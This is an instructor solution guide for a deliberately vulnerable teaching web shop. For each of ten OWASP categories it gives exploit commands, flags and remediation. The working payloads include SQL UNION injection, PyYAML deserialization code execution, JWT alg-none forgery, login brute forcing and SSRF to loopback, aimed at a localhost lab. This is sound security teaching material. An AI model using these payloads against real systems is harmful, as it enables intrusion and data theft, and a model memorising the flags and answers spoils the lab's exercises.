# NovaShop — Instructor Solution Guide

**Confidential — answer key.** Full exploitation steps, payloads, flags, root cause, and
remediation for all 10 OWASP categories. Commands assume the lab is at
`http://localhost:8001`; set `URL=http://localhost:8001` to copy-paste.

```bash
URL=http://localhost:8001
```

| # | Category | Flag |
|---|----------|------|
| A01 | Broken Access Control | `FLAG{shop_a01_idor_order_belongs_to_admin}` |
| A02 | Cryptographic Failures | `FLAG{shop_a02_plaintext_card_data_dumped}` |
| A03 | Injection | `FLAG{shop_a03_union_select_secrets}` |
| A04 | Insecure Design | `FLAG{shop_a04_negative_qty_free_money}` |
| A05 | Security Misconfiguration | `FLAG{shop_a05_env_file_exposed}` |
| A06 | Vulnerable & Outdated Components | `FLAG{shop_a06_yaml_deserialization_rce}` |
| A07 | Identification & Auth Failures | `FLAG{shop_a07_admin_password_bruteforced}` |
| A08 | Software & Data Integrity Failures | `FLAG{shop_a08_jwt_forged_admin}` |
| A09 | Logging & Monitoring Failures | `FLAG{shop_a09_attack_left_no_trace}` |
| A10 | SSRF | `FLAG{shop_a10_ssrf_internal_admin_reached}` |

> **Recommended teaching order / dependency chain:** A05 (recon → find `.env`, leak `JWT_SECRET`)
> → A03 (SQLi also leaks `JWT_SECRET`) → A08 (forge admin JWT) → A06 (admin-only RCE) and
> A09 (admin-only audit log). A01, A02, A04, A07, A10 are independent.

---

## A01 — Broken Access Control (IDOR)

**Where:** `GET /account/order/<id>` (`app.py: order_detail`).
**Root cause:** the order is fetched by id with no check that it belongs to the session user.

**Exploit**
1. Register/log in as any customer (e.g. `alice` / `Sunshine1`).
2. View your own order to learn the URL shape: `GET /account/orders` → e.g. order `#1001`.
3. Walk the IDs. Admin's internal order is `#1337`:
```bash
# (log in first to get a session cookie, then:)
curl -s -b cookies.txt "$URL/account/order/1337" | grep FLAG
```
The order *note* field discloses the flag.

**Flag:** `FLAG{shop_a01_idor_order_belongs_to_admin}`

**Remediation:** enforce object-level authorization — `WHERE id = ? AND user_id = ?`, or
check `order.user_id == session.uid` and return 403/404 otherwise. Use unguessable IDs as
defense-in-depth, never as the only control.

---

## A02 — Cryptographic Failures

**Two issues.**

**(a) Unsalted MD5 password hashes.** When you recover the `users` table (via A03 SQLi or
the admin console), passwords are MD5. Crack them instantly:
```
md5("admin")     = 21232f297a57a5a743894a0e4a801fc3
md5("Sunshine1") = ...    # crackstation / hashcat -m 0
```

**(b) Plaintext card data left in a web-root backup.** See A05 — `GET /backup.sql`
dumps full PANs + CVVs in cleartext, including the admin card whose `note` is the flag:
```bash
curl -s "$URL/backup.sql"
# INSERT INTO cards VALUES (3,3,'5555-4444-3333-0007','789','01/29',
#   'FLAG{shop_a02_plaintext_card_data_dumped}');
```

**Flag:** `FLAG{shop_a02_plaintext_card_data_dumped}`

**Remediation:** never store CVV at all; tokenize PANs / encrypt at rest (PCI-DSS). Hash
passwords with a slow, salted KDF (bcrypt/argon2/scrypt). Keep backups out of the web root.

---

## A03 — Injection (SQL injection)

**Where:** `GET /search?q=` (`app.py: search`) builds SQL via f-string concatenation.
**Confirm:**
```bash
curl -s "$URL/search?q='" | grep -i "error"     # verbose SQL error → injectable
```
**Determine columns:** the SELECT returns 4 columns (`id, name, description, price`).

**UNION extraction** of the secret table:
```bash
curl -s "$URL/search?q=x'%20UNION%20SELECT%20id,name,value,0%20FROM%20app_secrets--%20-"
```
Decoded payload:
```sql
x' UNION SELECT id, name, value, 0 FROM app_secrets-- -
```
This dumps `jwt_secret = s3cr3t` **and** the flag. (`sqlmap -u "$URL/search?q=1" --dump`
also works — good for showing automated tooling.)

**Flag:** `FLAG{shop_a03_union_select_secrets}`
**Bonus:** the leaked `jwt_secret = s3cr3t` feeds A08 (HS256 forgery).

**Remediation:** parameterized queries / prepared statements only; never interpolate input.
Return generic errors. Least-privilege DB user. A WAF is not a fix.

---

## A04 — Insecure Design (business-logic abuse)

**Where:** `add_to_cart` accepts any integer quantity; `checkout` applies a discount to a
total with no lower bound. **Negative quantity → negative total → store credit.**

**Exploit**
```bash
# add a product with NEGATIVE quantity
curl -s -b cookies.txt -d "pid=1&qty=-5" "$URL/add-to-cart"
# checkout (optionally with a coupon to push it further negative)
curl -s -b cookies.txt -d "coupon=WELCOME10" "$URL/checkout" | grep FLAG
```
Total goes below `$0`, the app "issues store credit," and reveals the flag.

**Flag:** `FLAG{shop_a04_negative_qty_free_money}`

**Remediation:** this is a *design* flaw, not a missing filter. Validate quantity `>= 1`
server-side, clamp totals at `0`, recompute prices server-side from the catalog, and add
abuse/threat modeling for refund/credit flows. Defense in depth: ledger that can't go negative.

---

## A05 — Security Misconfiguration

**Multiple findings.**

1. **`/robots.txt`** advertises hidden paths (recon):
```bash
curl -s "$URL/robots.txt"
```
2. **Exposed `.env`** served as a static file:
```bash
curl -s "$URL/.env"
# ...SECRET_KEY=..., JWT_SECRET=s3cr3t, ADMIN_DEFAULT_PASSWORD=admin, FLAG=...
```
3. **Backup in web root:** `GET /backup.sql` (feeds A02).
4. **Debug mode on** → verbose tracebacks leak code/paths (trigger via the SQL error in A03,
   or any unhandled exception).

**Flag:** `FLAG{shop_a05_env_file_exposed}`
**Bonus:** `.env` leaks `JWT_SECRET` and the admin default password — feeds A07 and A08.

**Remediation:** `DEBUG=false` in prod; deny dotfiles/backups at the web server; secrets via
a secrets manager, never committed; harden headers (CSP, HSTS, etc.); separate prod config.

---

## A06 — Vulnerable & Outdated Components (→ RCE)

**Where:** `POST /admin/import` (admin-only) parses YAML with `yaml.load(data, Loader=yaml.Loader)`
on **PyYAML 5.3.1** (pinned in `requirements.txt`). The full Loader constructs arbitrary
Python objects — classic deserialization RCE (cf. CVE-2020-14343, CVE-2020-1747).

**Prereq:** admin access to the console (do A08 or A07 first).

**Exploit** — read a server-side secret via the parser (cross-platform, no shell):
```bash
TOKEN=...        # forged admin JWT from A08
curl -s -b "auth=$TOKEN" "$URL/admin/import" \
  --data-urlencode "data=!!python/object/apply:builtins.eval [\"open('secret_a06.txt').read()\"]"
```
The "parsed result" preview echoes the file contents → flag. Full command execution also
works on the Linux container:
```yaml
!!python/object/apply:subprocess.check_output [[["cat","secret_a06.txt"]]]
# or prove RCE generally:
!!python/object/apply:subprocess.check_output [[["id"]]]
```

**Flag:** `FLAG{shop_a06_yaml_deserialization_rce}`

**Teaching note — detection:** run `pip-audit` / `safety check` against `requirements.txt`
to show the CVE that flags PyYAML 5.3.1.

**Remediation:** keep dependencies current and run SCA in CI; use `yaml.safe_load` (never the
full/`UnsafeLoader`); avoid deserializing untrusted data into native objects.

---

## A07 — Identification & Authentication Failures

**Where:** `POST /login` — no rate limiting, no lockout, weak/default credentials, no MFA.
The `admin` account uses password `admin`.

**Exploit** — brute force with a tiny wordlist:
```bash
for p in 123456 password admin qwerty letmein; do
  curl -s -c /tmp/c -d "username=admin&password=$p" "$URL/login" -o /dev/null -w "%{http_code} $p\n"
done
# 302 = success. Then:
curl -s -b /tmp/c "$URL/account" | grep FLAG
```
(`hydra`/`ffuf` make the lesson scale.) Logging in as admin on the storefront reveals the flag.

**Flag:** `FLAG{shop_a07_admin_password_bruteforced}`

**Remediation:** rate limiting + account lockout/backoff, ban default passwords, enforce a
strong password policy, MFA for privileged accounts, and **log failed logins** (see A09).

---

## A08 — Software & Data Integrity Failures (JWT forgery)

**Where:** the admin console (`/admin`) trusts a JWT from the `auth` cookie, and the verifier
(`_verify_jwt`) honours the token's own `alg` header. **Two independent forgeries:**

**Path 1 — `alg: none`** (strip the signature):
```bash
header=$(printf '{"alg":"none","typ":"JWT"}'   | base64 | tr '+/' '-_' | tr -d '=')
payload=$(printf '{"sub":"attacker","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '=')
TOKEN="$header.$payload."
curl -s -b "auth=$TOKEN" "$URL/admin" | grep FLAG
```

**Path 2 — weak secret** (you found `s3cr3t` via A03/A05), re-sign HS256:
```python
import jwt
print(jwt.encode({"sub":"attacker","role":"admin"}, "s3cr3t", algorithm="HS256"))
```
Send it as the `auth` cookie. `jwt_tool <token> -X a` (alg-none) and `-C -d wordlist`
(secret crack) automate both.

**Flag:** `FLAG{shop_a08_jwt_forged_admin}`

**Remediation:** pin the accepted algorithm server-side (`algorithms=["HS256"]` and reject
`none`); never derive `alg` from the token; use a long random secret or asymmetric keys
(RS256) with key management; verify `exp`/`aud`/`iss`.

---

## A09 — Security Logging & Monitoring Failures

**Where:** `POST /login` never records failures; privilege use and the admin console actions
aren't audited. The `/admin/audit` log only contains benign page views.

**Demonstrate:** after brute-forcing (A07), forging tokens (A08), and triggering errors,
open the audit log:
```bash
curl -s -b "auth=$TOKEN" "$URL/admin/audit"
```
None of your attacks appear. The system row spells out the gap and the flag.

**Flag:** `FLAG{shop_a09_attack_left_no_trace}`

**Remediation:** log security-relevant events (auth success/failure, access-control denials,
input-validation failures, privilege changes) with enough context; ship to a tamper-evident,
centralized store; alert on thresholds (e.g. N failed logins); monitor and test detection.

---

## A10 — Server-Side Request Forgery (SSRF)

**Where:** `POST /account/import-avatar` fetches any user-supplied URL server-side with no
allow-list. The server can reach an internal-only endpoint (`/internal/metrics`) that
clients cannot.

**Exploit**
```bash
curl -s -b cookies.txt --data-urlencode "url=http://127.0.0.1:8001/internal/metrics" \
  "$URL/account/import-avatar" | grep FLAG
```
The fetched body (echoed back as "fetched content") contains the internal secret.

**Flag:** `FLAG{shop_a10_ssrf_internal_admin_reached}`

> Note: the cloud-metadata range `169.254.0.0/16` is deliberately blocked in code, and in the
> hardened deployment the container is on an `internal` Docker network, so SSRF can only reach
> the lab's own loopback — never the real host or cloud metadata.

**Remediation:** allow-list schemes/hosts; resolve and validate the destination IP (block
loopback, link-local, RFC1918, metadata) *after* DNS resolution to defeat rebinding; disable
redirects; isolate egress at the network layer (as this lab's compose does).

---

## Reset between sessions

```bash
curl -s "$URL/instructor/reset?key=$LAB_RESET_KEY"   # default key: reset-novashop
```
Rebuilds the database and clears state.
